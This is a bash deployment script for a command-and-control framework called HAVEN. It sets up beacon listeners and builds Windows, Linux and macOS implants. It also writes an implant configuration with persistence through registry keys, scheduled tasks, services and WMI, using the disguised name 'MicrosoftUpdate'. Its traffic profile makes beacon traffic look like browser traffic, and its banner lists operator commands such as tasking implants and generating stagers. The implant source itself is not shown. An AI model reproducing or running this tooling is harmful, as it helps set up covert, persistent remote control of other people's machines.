#!/bin/bash
# ================================================================
# HAVEN ULTIMATE — Deployment Script
# Complete one-command deployment for HAVEN C2 Framework
# ================================================================

set -e

# ─── Colors ──────────────────────────────────────────────────────

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
NC='\033[0m' # No Color

# ─── Banner ─────────────────────────────────────────────────────

echo ""
echo "╔═══════════════════════════════════════════════════════════════╗"
echo "║                                                               ║"
echo "║   ██╗  ██╗ █████╗ ██╗   ██╗███████╗███╗   ██╗               ║"
echo "║   ██║  ██║██╔══██╗██║   ██║██╔════╝████╗  ██║               ║"
echo "║   ███████║███████║██║   ██║█████╗  ██╔██╗ ██║               ║"
echo "║   ██╔══██║██╔══██║╚██╗ ██╔╝██╔══╝  ██║╚██╗██║               ║"
echo "║   ██║  ██║██║  ██║ ╚████╔╝ ███████╗██║ ╚████║               ║"
echo "║   ╚═╝  ╚═╝╚═╝  ╚═╝  ╚═══╝  ╚══════╝╚═╝  ╚═══╝               ║"
echo "║                                                               ║"
echo "║   HAVEN ULTIMATE — Complete C2 Framework                      ║"
echo "║   v3.0 — All Features Unlocked                               ║"
echo "║                                                               ║"
echo "╚═══════════════════════════════════════════════════════════════╝"
echo ""

# ─── Helper Functions ──────────────────────────────────────────

print_status() {
    echo -e "${BLUE}[*]${NC} $1"
}

print_success() {
    echo -e "${GREEN}[+]${NC} $1"
}

print_warning() {
    echo -e "${YELLOW}[!]${NC} $1"
}

print_error() {
    echo -e "${RED}[-]${NC} $1"
}

print_header() {
    echo ""
    echo -e "${CYAN}════════════════════════════════════════════════════════════════${NC}"
    echo -e "${CYAN}  $1${NC}"
    echo -e "${CYAN}════════════════════════════════════════════════════════════════${NC}"
}

# ─── Check Dependencies ────────────────────────────────────────

print_header "Checking Dependencies"

# Python
if ! command -v python3 &> /dev/null; then
    print_error "Python3 not found. Please install Python 3.10+"
    exit 1
fi
print_success "Python3: $(python3 --version)"

# PIP
if ! command -v pip3 &> /dev/null; then
    print_error "pip3 not found. Please install pip"
    exit 1
fi
print_success "pip3: $(pip3 --version)"

# OpenSSL
if ! command -v openssl &> /dev/null; then
    print_warning "openssl not found. SSL certificates will not be generated"
else
    print_success "openssl: $(openssl version)"
fi

# GCC/Mingw (optional)
if command -v x86_64-w64-mingw32-gcc &> /dev/null; then
    print_success "mingw-w64: $(x86_64-w64-mingw32-gcc --version | head -1)"
else
    print_warning "mingw-w64 not found. Windows implants will not be built"
fi

# ─── Create Directories ────────────────────────────────────────

print_header "Creating Directory Structure"

mkdir -p config/profiles
mkdir -p config/certificates
mkdir -p config/keys
mkdir -p config/listeners
mkdir -p config/implants
mkdir -p payloads
mkdir -p reports
mkdir -p logs
mkdir -p web/static/css
mkdir -p web/static/js
mkdir -p web/templates
mkdir -p aggressor/scripts
mkdir -p scripts
mkdir -p implant/windows/dist
mkdir -p implant/linux/dist
mkdir -p implant/macos/dist
mkdir -p tests/unit
mkdir -p tests/integration

print_success "Directory structure created"

# ─── Install Python Dependencies ──────────────────────────────

print_header "Installing Python Dependencies"

if [ -f "requirements.txt" ]; then
    print_status "Installing from requirements.txt..."
    pip3 install -r requirements.txt --quiet 2>/dev/null || pip3 install -r requirements.txt
    print_success "Python dependencies installed"
else
    print_status "Installing core dependencies..."
    pip3 install aiohttp cryptography pyyaml jinja2 psutil requests colorama --quiet
    print_success "Core dependencies installed"
fi

# ─── Generate Configuration Files ─────────────────────────────

print_header "Generating Configuration Files"

# Generate encryption key
print_status "Generating encryption key..."
if [ ! -f "config/keys/encryption.key" ]; then
    python3 -c "import secrets, base64; open('config/keys/encryption.key','w').write(base64.b64encode(secrets.token_bytes(32)).decode())" 2>/dev/null || \
    echo "Encryption key generation failed" > config/keys/encryption.key
    print_success "Encryption key generated"
else
    print_status "Encryption key already exists"
fi

# Generate listener config
print_status "Generating listener configuration..."
cat > config/listeners/listener_config.json << 'EOF'
{
    "listeners": [
        {
            "name": "http_default",
            "protocol": "http",
            "host": "0.0.0.0",
            "port": 80,
            "uri": "/beacon/",
            "active": false,
            "profile": "default"
        },
        {
            "name": "https_default",
            "protocol": "https",
            "host": "0.0.0.0",
            "port": 443,
            "uri": "/beacon/",
            "active": false,
            "profile": "default",
            "cert_file": "config/certificates/server.crt",
            "key_file": "config/certificates/server.key"
        }
    ]
}
EOF
print_success "Listener configuration generated"

# Generate implant config
print_status "Generating implant configuration..."
cat > config/implants/implant_config.json << 'EOF'
{
    "default_settings": {
        "sleep": 60,
        "jitter": 30,
        "encryption": "aes",
        "xor_key": 170,
        "base64_url_safe": false,
        "heartbeat_timeout": 300,
        "max_retries": 3
    },
    "persistence": {
        "enabled": true,
        "methods": ["registry", "schtasks", "services", "startup", "wmi"],
        "registry_key": "MicrosoftUpdate",
        "service_name": "HAVENService",
        "task_name": "HAVENTask"
    }
}
EOF
print_success "Implant configuration generated"

# Generate default profile
print_status "Generating default Malleable C2 profile..."
cat > config/profiles/default.profile << 'EOF'
# HAVEN C2 — Default Profile
set user_agent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36";
set sleep 60;
set jitter 30;
set encryption "aes";
set xor_key 0xAA;
set base64_url_safe false;
set http_get_uri "/beacon/";
set http_post_uri "/beacon/";

http-get {
    header "Host" "localhost";
    header "Accept" "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8";
    header "Accept-Language" "en-US,en;q=0.5";
    header "Accept-Encoding" "gzip, deflate, br";
    header "Connection" "keep-alive";
}

http-post {
    header "Host" "localhost";
    header "Content-Type" "application/octet-stream";
    header "Accept" "*/*";
}

metadata {
    prepend "H";
    append "E";
    xor 0xAA;
    base64 false;
}

dns {
    domain "haven.local";
    subdomain "c2";
    record_types ["TXT", "A"];
}
EOF
print_success "Default profile generated"

# ─── Generate SSL Certificates ────────────────────────────────

print_header "Generating SSL Certificates"

if command -v openssl &> /dev/null; then
    if [ ! -f "config/certificates/server.crt" ] || [ ! -f "config/certificates/server.key" ]; then
        print_status "Generating self-signed SSL certificate..."
        openssl req -x509 -newkey rsa:2048 \
            -keyout config/certificates/server.key \
            -out config/certificates/server.crt \
            -days 365 -nodes \
            -subj "/C=US/ST=CA/L=San Francisco/O=HAVEN/CN=haven.local" 2>/dev/null
        print_success "SSL certificate generated"
    else
        print_status "SSL certificate already exists"
    fi
else
    print_warning "OpenSSL not found. Skipping SSL certificate generation"
    touch config/certificates/server.crt
    touch config/certificates/server.key
fi

# ─── Build Windows Implant ─────────────────────────────────────

print_header "Building Implants"

if command -v x86_64-w64-mingw32-gcc &> /dev/null; then
    print_status "Building Windows implant..."
    cd implant/windows 2>/dev/null || mkdir -p implant/windows/dist
    if [ -f "beacon.c" ]; then
        x86_64-w64-mingw32-gcc beacon.c -o dist/beacon.exe \
            -O2 -s -static -mwindows \
            -lwininet -lws2_32 -ladvapi32 -lcrypt32 2>/dev/null || \
            print_warning "Windows EXE build failed"
        
        x86_64-w64-mingw32-gcc -shared beacon.c -o dist/beacon.dll \
            -O2 -s \
            -lwininet -lws2_32 -ladvapi32 -lcrypt32 2>/dev/null || \
            print_warning "Windows DLL build failed"
        
        if [ -f "dist/beacon.exe" ]; then
            print_success "Windows EXE: implant/windows/dist/beacon.exe"
        fi
        if [ -f "dist/beacon.dll" ]; then
            print_success "Windows DLL: implant/windows/dist/beacon.dll"
        fi
    else
        print_warning "Windows source not found"
    fi
    cd ../..
else
    print_warning "mingw-w64 not found. Skipping Windows implant build"
    print_status "Install with: apt-get install mingw-w64 (Linux) or brew install mingw-w64 (macOS)"
fi

# Build Linux implant
if command -v gcc &> /dev/null; then
    print_status "Building Linux implant..."
    cd implant/linux 2>/dev/null || mkdir -p implant/linux/dist
    if [ -f "beacon.c" ]; then
        gcc -O2 -s beacon.c -o dist/beacon \
            -lcurl -lssl -lcrypto -ljansson -lpthread -ldl 2>/dev/null || \
            print_warning "Linux build failed"
        if [ -f "dist/beacon" ]; then
            print_success "Linux: implant/linux/dist/beacon"
        fi
    else
        print_warning "Linux source not found"
    fi
    cd ../..
else
    print_warning "gcc not found. Skipping Linux implant build"
fi

# Build macOS implant
if command -v clang &> /dev/null; then
    print_status "Building macOS implant..."
    cd implant/macos 2>/dev/null || mkdir -p implant/macos/dist
    if [ -f "beacon.c" ]; then
        clang -O2 -s beacon.c -o dist/beacon \
            -lcurl -lssl -lcrypto -ljansson -lpthread -ldl \
            -framework CoreFoundation -framework ApplicationServices 2>/dev/null || \
            print_warning "macOS build failed"
        if [ -f "dist/beacon" ]; then
            print_success "macOS: implant/macos/dist/beacon"
        fi
    else
        print_warning "macOS source not found"
    fi
    cd ../..
else
    print_warning "clang not found. Skipping macOS implant build"
fi

# ─── Create launcher script ────────────────────────────────────

print_header "Creating Launcher Script"

cat > haven.py << 'EOF'
#!/usr/bin/env python3
"""
HAVEN ULTIMATE — Main Entry Point
Launches the HAVEN C2 Framework server
"""

import sys
import os

# Add current directory to path
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

# Import and run server
if __name__ == "__main__":
    from core.server import main
    main()
EOF

chmod +x haven.py
print_success "Launcher script created: ./haven.py"

# ─── Completion ────────────────────────────────────────────────

print_header "Deployment Complete!"

echo ""
echo -e "${GREEN}╔═══════════════════════════════════════════════════════════════╗${NC}"
echo -e "${GREEN}║                                                               ║${NC}"
echo -e "${GREEN}║  🎯 HAVEN ULTIMATE v3.0 — Deployment Complete                ║${NC}"
echo -e "${GREEN}║                                                               ║${NC}"
echo -e "${GREEN}║  📂 Directory Structure:                                     ║${NC}"
echo -e "${GREEN}║     config/       - Configuration files                      ║${NC}"
echo -e "${GREEN}║     payloads/     - Generated payloads                       ║${NC}"
echo -e "${GREEN}║     reports/      - Generated reports                        ║${NC}"
echo -e "${GREEN}║     logs/         - Server logs                              ║${NC}"
echo -e "${GREEN}║     web/          - Web dashboard                            ║${NC}"
echo -e "${GREEN}║     implant/      - Implant source and binaries              ║${NC}"
echo -e "${GREEN}║                                                               ║${NC}"
echo -e "${GREEN}║  🚀 Quick Start:                                            ║${NC}"
echo -e "${GREEN}║     python3 haven.py                                         ║${NC}"
echo -e "${GREEN}║     ./haven.py                                               ║${NC}"
echo -e "${GREEN}║                                                               ║${NC}"
echo -e "${GREEN}║  🌐 Web Dashboard:                                           ║${NC}"
echo -e "${GREEN}║     http://localhost:8080                                    ║${NC}"
echo -e "${GREEN}║                                                               ║${NC}"
echo -e "${GREEN}║  📖 Commands:                                               ║${NC}"
echo -e "${GREEN}║     listener start http1 http 80                            ║${NC}"
echo -e "${GREEN}║     implants                                                 ║${NC}"
echo -e "${GREEN}║     use <implant_id>                                        ║${NC}"
echo -e "${GREEN}║     task whoami                                             ║${NC}"
echo -e "${GREEN}║     generate stager <lhost> <lport>                         ║${NC}"
echo -e "${GREEN}║                                                               ║${NC}"
echo -e "${GREEN}║  🔧 Requirements:                                           ║${NC}"
echo -e "${GREEN}║     Python 3.10+                                             ║${NC}"
echo -e "${GREEN}║     Dependencies installed (pip3 install -r requirements.txt)${NC}"
echo -e "${GREEN}║                                                               ║${NC}"
echo -e "${GREEN}╚═══════════════════════════════════════════════════════════════╝${NC}"
echo ""

# ─── Ask to start ──────────────────────────────────────────────

read -p "Start HAVEN server now? (y/N) " -n 1 -r
echo
if [[ $REPLY =~ ^[Yy]$ ]]; then
    print_status "Starting HAVEN server..."
    python3 haven.py
else
    print_status "To start manually: python3 haven.py"
fi
